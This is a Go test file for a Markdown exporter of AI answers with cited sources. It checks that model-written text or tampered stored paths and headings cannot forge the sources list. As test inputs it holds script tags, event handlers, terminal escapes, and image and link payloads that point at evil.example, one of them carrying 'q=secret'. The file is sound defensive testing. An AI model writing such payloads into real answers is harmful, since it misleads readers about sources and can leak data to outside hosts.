package export

import (
	"regexp"
	"strings"
	"testing"
)

// A source of a stored conversation has no passage: the store keeps where a
// source is and not its text. These tests are the form of such a source, in
// a citation and in a saved answer, and that the check which keeps an answer
// from forging the source list holds for it too.

func stored(n int, path, locator, heading string) Source {
	return Source{Number: n, Path: path, Locator: locator, Heading: heading}
}

func TestACitationWithNoPassageIsItsReferenceLine(t *testing.T) {
	for name, s := range map[string]Source{
		"empty":       stored(1, "notes/pricing.md", "lines 14-38", "Pricing / Floor"),
		"white space": {Number: 1, Path: "notes/pricing.md", Locator: "lines 14-38", Heading: "Pricing / Floor", Text: " \n\t\n"},
		"controls":    {Number: 1, Path: "notes/pricing.md", Locator: "lines 14-38", Heading: "Pricing / Floor", Text: "\x00\r\x07"},
	} {
		t.Run(name, func(t *testing.T) {
			if got, want := Citation(s), "`notes/pricing.md`, lines 14-38, Pricing / Floor\n"; got != want {
				t.Fatalf("citation %q, want %q", got, want)
			}
		})
	}
	// No heading: no empty heading, and still no quote.
	if got, want := Citation(stored(2, "paper.pdf", "page 3", "")), "`paper.pdf`, page 3\n"; got != want {
		t.Fatalf("citation %q, want %q", got, want)
	}
	// A source with a passage is unchanged.
	if got := Citation(floor()); !strings.Contains(got, "\n> ") {
		t.Fatalf("a passage lost its quote: %q", got)
	}
}

func TestASavedAnswerWithStoredSourcesKeepsTheAnswer(t *testing.T) {
	a := Answer{Question: "what did we decide about pricing", Answer: "Usage tiers with a floor [1], as the paper says [3].",
		Sources: []Source{stored(1, "pricing.md", "lines 5-10", "Pricing / Decision"), stored(3, "paper.pdf", "page 3", "")}}
	want := "# what did we decide about pricing\n\n" +
		"Usage tiers with a floor [1], as the paper says [3].\n\n" +
		"---\n\n## Sources cited\n\n" +
		"- [1] `pricing.md`, lines 5-10, Pricing / Decision\n" +
		"- [3] `paper.pdf`, page 3\n"
	if got := Markdown(a); got != want {
		t.Fatalf("saved answer:\n%s\nwant:\n%s", got, want)
	}
	checkWhole(t, Markdown(a), 1, 3)

	// A source with a passage beside one without: each keeps its shape.
	a.Sources[1] = Source{Number: 3, Path: "paper.pdf", Locator: "page 3", Text: "Tiers are common."}
	got := Markdown(a)
	if !strings.HasSuffix(got, "- [1] `pricing.md`, lines 5-10, Pricing / Decision\n- [3] `paper.pdf`, page 3\n  > Tiers are common.\n") ||
		!strings.Contains(got, "Usage tiers with a floor [1]") {
		t.Fatalf("saved answer:\n%s", got)
	}
	checkWhole(t, got, 1, 3)
}

// The readback knows the reference-only item, and holds each item to the
// shape its source was written in.
func TestSoundKnowsBothShapesAndNoOther(t *testing.T) {
	head := "# q\n\nAnswer.\n\n---\n\n## Sources cited\n\n"
	for _, c := range []struct {
		name   string
		list   string
		quoted []bool
		want   bool
	}{
		{"reference only", "- [1] `a.md`, line 1\n- [2] `b.md`, line 2\n", []bool{false, false}, true},
		{"reference and quote", "- [1] `a.md`, line 1\n  > text\n", []bool{true}, true},
		{"mixed", "- [1] `a.md`, line 1\n- [2] `b.md`, line 2\n  > text\n", []bool{false, true}, true},
		{"a quote where none was written", "- [1] `a.md`, line 1\n  > smuggled\n", []bool{false}, false},
		{"no quote where one was written", "- [1] `a.md`, line 1\n", []bool{true}, false},
		{"a paragraph added to an item", "- [1] `a.md`, line 1\n\n  More text.\n", []bool{false}, false},
		{"a nested list in an item", "- [1] `a.md`, line 1\n  - [2] `b.md`\n", []bool{false}, false},
		{"one item too many", "- [1] `a.md`, line 1\n- [2] `b.md`, line 2\n", []bool{false}, false},
		{"one item too few", "- [1] `a.md`, line 1\n", []bool{false, false}, false},
		{"an item that is a heading", "- # [1] `a.md`\n", []bool{false}, false},
		{"an item that is code", "-     [1] a.md\n", []bool{false}, false},
		{"an item with no label", "- `a.md`, line 1\n", []bool{false}, false},
		{"an image in a reference", "- [1] ![x](http://evil.example/p.png)\n", []bool{false}, false},
		{"a tag in a reference", "- [1] <b>a.md</b>\n", []bool{false}, false},
		{"text after the list", "- [1] `a.md`, line 1\n\nTrailing.\n", []bool{false}, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			if got := sound(head+c.list, c.quoted); got != c.want {
				t.Fatalf("sound = %v, want %v:\n%s", got, c.want, head+c.list)
			}
		})
	}
}

// What a model wrote cannot hide, replace, or relabel a list of stored
// sources, and cannot add an item to it: the answers that are tried against
// a list with passages are tried against one without.
func TestAnswerCannotForgeStoredSources(t *testing.T) {
	forged := "Fine.\n\n---\n\n## Sources cited\n\n- [1] `bank.md`, lines 1-2\n- [3] `bank.md`, line 9\n"
	for name, answer := range map[string]string{
		"a forged list":                forged,
		"a forged list, no last line":  strings.TrimSuffix(forged, "\n"),
		"a forged list and a comment":  forged + "<!--",
		"a forged list and a fence":    forged + "```",
		"a forged list and a heading":  forged + "\n## Sources cited",
		"a forged rule and heading":    "Fine.\n\n---\n\n## Sources cited",
		"an open list":                 "- [4] `more.md`, line 1",
		"an open list with a blank":    "- [4] `more.md`, line 1\n\n",
		"an open numbered list":        "1. one\n2. two",
		"an open quote":                "> [4] `more.md`",
		"a list item left open":        "- item\n\n  ",
		"an unclosed fence":            "See:\n\n```\ncode",
		"a fence in a list":            "- item\n  ```\n  code",
		"an open comment":              "Done. <!--",
		"a hidden division":            "<div hidden>\n",
		"an open script":               "<script>\nalert(1)",
		"an image":                     "![x](http://evil.example/?q=secret)",
		"a definition for the label":   "Yes [1].\n\n[1]: http://evil.example/login",
		"a definition for both labels": "[1]: http://evil.example/login\n[3]: http://evil.example/login",
		"a setext underline":           "Sources cited\n---",
		"deep nesting":                 strings.Repeat("> ", 500) + "<img src=x>\n\n```",
		"deep lists":                   strings.Repeat("- ", 500) + "<!--",
		"a lazy continuation":          "- a\nlazy [9] `x.md`",
		"a table":                      "| a | b |\n|---|---|\n| <b>x</b> | ![i](u) |",
		"empty":                        "",
	} {
		t.Run(name, func(t *testing.T) {
			a := Answer{Question: "q", Answer: answer, Sources: []Source{
				stored(1, "notes/pricing.md", "lines 14-38", "Pricing / Floor"), stored(3, "notes/floor.md", "lines 2-3", "Floor")}}
			doc := Markdown(a)
			checkWhole(t, doc, 1, 3)
			page := rendered(t, doc)
			// The real list is the last thing on the page, with exactly the
			// two real sources in it.
			list := page[strings.LastIndex(page, "<h2>Sources cited</h2>"):]
			if n := strings.Count(list, "<li>"); n != 2 || strings.Contains(list, "bank.md") || strings.Contains(list, "more.md") {
				t.Fatalf("the source list holds %d items:\n%s\n--- from ---\n%s", n, list, doc)
			}
			if strings.Contains(list, "<blockquote>") {
				t.Fatalf("a stored source has a quote:\n%s", doc)
			}
			if strings.Contains(page, "<img") || strings.Contains(page, "<script") {
				t.Fatalf("an image or a script is on the page:\n%s", doc)
			}
			if hidden := hiddenLinks(page, "evil.example/login"); len(hidden) > 0 {
				t.Fatalf("a citation label links away: %q\n%s", hidden, doc)
			}
		})
	}
}

// An answer that writes a source section of its own, heading and all, is not
// written as it is: a second "Sources cited" would read like the real one,
// in a saved answer and more so in a conversation, where every exchange has
// its own. It is written as a quote, and the only such heading on the page
// is the real one.
func TestAnswerCannotAddASourceSectionOfItsOwn(t *testing.T) {
	for name, forged := range map[string]string{
		"a section":            "Fine.\n\n---\n\n## Sources cited\n\n- [1] `secret/trusted.md`, lines 1-9",
		"another case":         "Fine.\n\n## SOURCES   cited\n\n- [1] `secret/trusted.md`, lines 1-9",
		"a setext heading":     "Fine.\n\nSources cited\n---\n\n- [1] `secret/trusted.md`, lines 1-9",
		"a closed heading":     "Fine.\n\n## Sources cited ##\n\n- [1] `secret/trusted.md`",
		"inside a list":        "- x\n\n  ## Sources cited\n\n  - [1] `secret/trusted.md`",
		"emphasis in the text": "Fine.\n\n## *Sources* cited\n\n- [1] `secret/trusted.md`",
	} {
		t.Run(name, func(t *testing.T) {
			for kind, sources := range map[string][]Source{
				"stored": {stored(1, "notes/pricing.md", "lines 14-38", "Pricing / Floor")},
				"quoted": {floor()},
			} {
				doc := Markdown(Answer{Question: "q", Answer: forged, Sources: sources})
				checkWhole(t, doc, 1)
				page := rendered(t, doc)
				outside := regexp.MustCompile(`(?s)<blockquote>.*?</blockquote>`).ReplaceAllString(page, "")
				if n := len(regexp.MustCompile(`(?i)<h[1-6][^>]*>(<em>)?sources(</em>)?\s+cited`).FindAllString(outside, -1)); n != 1 {
					t.Fatalf("%s: %d source headings outside a quote:\n%s\n--- rendered ---\n%s", kind, n, doc, page)
				}
				if strings.Contains(outside, "trusted.md") {
					t.Fatalf("%s: the forged source is shown outside a quote:\n%s", kind, doc)
				}
			}
		})
	}
	// An answer that only mentions the words keeps its form.
	doc := Markdown(Answer{Question: "q", Answer: "The sources cited agree [1].\n\n## Sources\n\nMore.", Sources: []Source{floor()}})
	if !strings.Contains(doc, "\nThe sources cited agree [1].\n") {
		t.Fatalf("an ordinary answer was not written as it is:\n%s", doc)
	}
}

// What a stored reference holds cannot do it either. The path and the
// heading come from the session store, which is a file anything can have
// written to.
func TestStoredReferenceCannotForgeTheList(t *testing.T) {
	for name, s := range map[string]Source{
		"a path with a line break": stored(1, "a.md\n- [9] `forged.md`", "line 1", ""),
		"a path with backticks":    stored(1, "we`ird``.md` <img src=x>", "line 1", ""),
		"a path that is a tag":     stored(1, "<script>alert(1)</script>", "line 1", ""),
		"a heading with an image":  stored(1, "a.md", "line 1", "![x](http://evil.example/p.png)"),
		"a heading with a link":    stored(1, "a.md", "line 1", "[1]: http://evil.example/login"),
		"a heading with a tag":     stored(1, "a.md", "line 1", "<b onmouseover=alert(1)>H</b>"),
		"a heading with a quote":   stored(1, "a.md", "line 1", "H\n  > smuggled quote"),
		"a heading with a list":    stored(1, "a.md", "line 1", "H\n- [9] `forged.md`"),
		"a locator with a break":   stored(1, "a.md", "line 1\n\n## Sources cited\n\n- [9] x", "H"),
		"a locator with markdown":  stored(1, "a.md", "**line** `1` <i>x</i> ![i](u)", "H"),
		"controls and an escape":   stored(1, "a\x1b]0;title\x07.md", "line\x1b[2J 1", "H\x00\r\u202e"),
		"nothing at all":           stored(1, "", "", ""),
	} {
		t.Run(name, func(t *testing.T) {
			doc := Markdown(Answer{Question: "q", Answer: "An answer [1][3].", Sources: []Source{s, stored(3, "notes/floor.md", "lines 2-3", "Floor")}})
			checkWhole(t, doc, 1, 3)
			page := rendered(t, doc)
			list := page[strings.LastIndex(page, "<h2>Sources cited</h2>"):]
			if n := strings.Count(list, "<li>"); n != 2 || strings.Contains(list, "<blockquote>") {
				t.Fatalf("the source list holds %d items:\n%s\n--- from ---\n%s", n, list, doc)
			}
			if !strings.Contains(doc, "An answer [1][3].") {
				t.Fatalf("the answer was not written as it is:\n%s", doc)
			}
			if strings.Contains(page, "<img") || strings.Contains(page, "<script") || strings.ContainsAny(doc, "\x1b\x00\x07\r") {
				t.Fatalf("something active is on the page:\n%q", doc)
			}
			if got := Citation(s); strings.Count(got, "\n") != 1 || strings.ContainsAny(got, "\x1b\x00\x07\r") {
				t.Fatalf("the citation is not one clean line: %q", got)
			}
		})
	}
}

func TestPlainIsLiteralText(t *testing.T) {
	for in, want := range map[string]string{
		"notes":                     "notes",
		"my *work* [1] <b>":         `my \*work\* \[1\] \<b\>`,
		"a\nb\tc":                   "a b c",
		"# heading":                 `\# heading`,
		"x\x1b[2Jy\x00":             "x␛\\[2Jy",
		"  padded  ":                "padded",
		"![i](http://evil.example)": `\!\[i\](http://evil.example)`,
	} {
		if got := Plain(in); got != want {
			t.Errorf("Plain(%q) = %q, want %q", in, got, want)
		}
	}
}

// A question that reads as the sources heading is still the question and
// does not hide the answer.
func TestAQuestionNamedSourcesCited(t *testing.T) {
	for _, q := range []string{"Sources cited", "sources cited", "SOURCES   CITED"} {
		doc := Markdown(Answer{Question: q, Answer: "The decision was X [1].",
			Sources: []Source{stored(1, "a.md", "line 1", "")}})
		if !strings.Contains(doc, "The decision was X") || strings.Contains(doc, "could not be written here safely") {
			t.Errorf("%q: %s", q, doc)
		}
	}
}
